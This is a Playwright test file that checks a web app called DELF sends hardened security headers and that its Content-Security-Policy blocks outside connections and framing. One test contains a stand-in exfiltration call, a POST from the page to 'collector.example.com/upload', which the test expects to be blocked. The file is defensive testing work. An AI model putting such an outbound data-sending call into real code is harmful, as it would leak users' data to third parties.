import { MOCK } from "./helpers/realtime-provider";
import { EXPECTED_CSP_VIOLATION, expect, test } from "./helpers/fixtures";

/**
 * Day 20: the security headers reach pages, API responses and static files,
 * and the Content-Security-Policy really blocks foreign connections and
 * framing in the browser.
 */
const EXPECTED = {
  "x-content-type-options": "nosniff",
  "x-frame-options": "DENY",
  "referrer-policy": "strict-origin-when-cross-origin",
  "cross-origin-opener-policy": "same-origin",
};

function expectHardened(headers: Record<string, string>, label: string) {
  for (const [key, value] of Object.entries(EXPECTED)) {
    expect(headers[key], `${label}: ${key}`).toBe(value);
  }
  const csp = headers["content-security-policy"] ?? "";
  expect(csp, label).toContain("default-src 'self'");
  expect(csp, label).toContain("connect-src 'self' https://api.openai.com");
  expect(csp, label).toContain("frame-ancestors 'none'");
  expect(csp, label).toContain("object-src 'none'");
  expect(headers["permissions-policy"], label).toContain("camera=(self)");
  expect(headers["x-powered-by"], label).toBeUndefined();
}

test("pages, API responses and static files carry the security headers", async ({
  page,
  request,
}) => {
  const response = await page.goto("/");
  expectHardened(response!.headers(), "landing page");
  // (The framing test below relies on this title not appearing in a refused frame.)
  await expect(page).toHaveTitle(/DELF/);

  // An API error response (signed out, cross-origin check first).
  const api = await request.post("/api/sessions", { data: {} });
  expect(api.status()).toBeGreaterThanOrEqual(400);
  expectHardened(api.headers(), "API response");

  const script = await page.locator("script[src]").first().getAttribute("src");
  const asset = await request.get(script!);
  expect(asset.ok()).toBe(true);
  expectHardened(asset.headers(), "static script");

  const notFound = await request.get("/this-page-does-not-exist");
  expect(notFound.status()).toBe(404);
  expectHardened(notFound.headers(), "404 page");
});

test("the browser refuses connections to hosts outside the policy", async ({ page }) => {
  test.info().annotations.push(EXPECTED_CSP_VIOLATION);
  await page.goto("/");
  const outcome = await page.evaluate(async () => {
    const violations: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) =>
      violations.push(`${event.effectiveDirective} ${event.blockedURI}`),
    );
    let fetched = true;
    try {
      await fetch("https://collector.example.com/upload", { method: "POST", body: "frame" });
    } catch {
      fetched = false;
    }
    await new Promise((resolve) => setTimeout(resolve, 100));
    return { fetched, violations };
  });
  expect(outcome.fetched).toBe(false);
  expect(outcome.violations).toEqual(["connect-src https://collector.example.com/upload"]);
});

test("the app cannot be framed by another site", async ({ page }) => {
  test.info().annotations.push(EXPECTED_CSP_VIOLATION);
  // A page on another origin (the local stand-in's port) tries to embed the app.
  const app = new URL("/", test.info().project.use.baseURL).href;
  await page.route(`${MOCK}/__frame-host`, (route) =>
    route.fulfill({
      contentType: "text/html",
      body: `<!doctype html><title>Framer</title><iframe src="${app}"></iframe>`,
    }),
  );
  await page.goto(`${MOCK}/__frame-host`);
  await page.waitForTimeout(1500);
  const frame = page.frames().find((candidate) => candidate !== page.mainFrame());
  expect(frame).toBeDefined();
  // A refused frame never gets the app's document.
  const title = await frame!.title().catch(() => "");
  expect(title).not.toMatch(/DELF/);
});
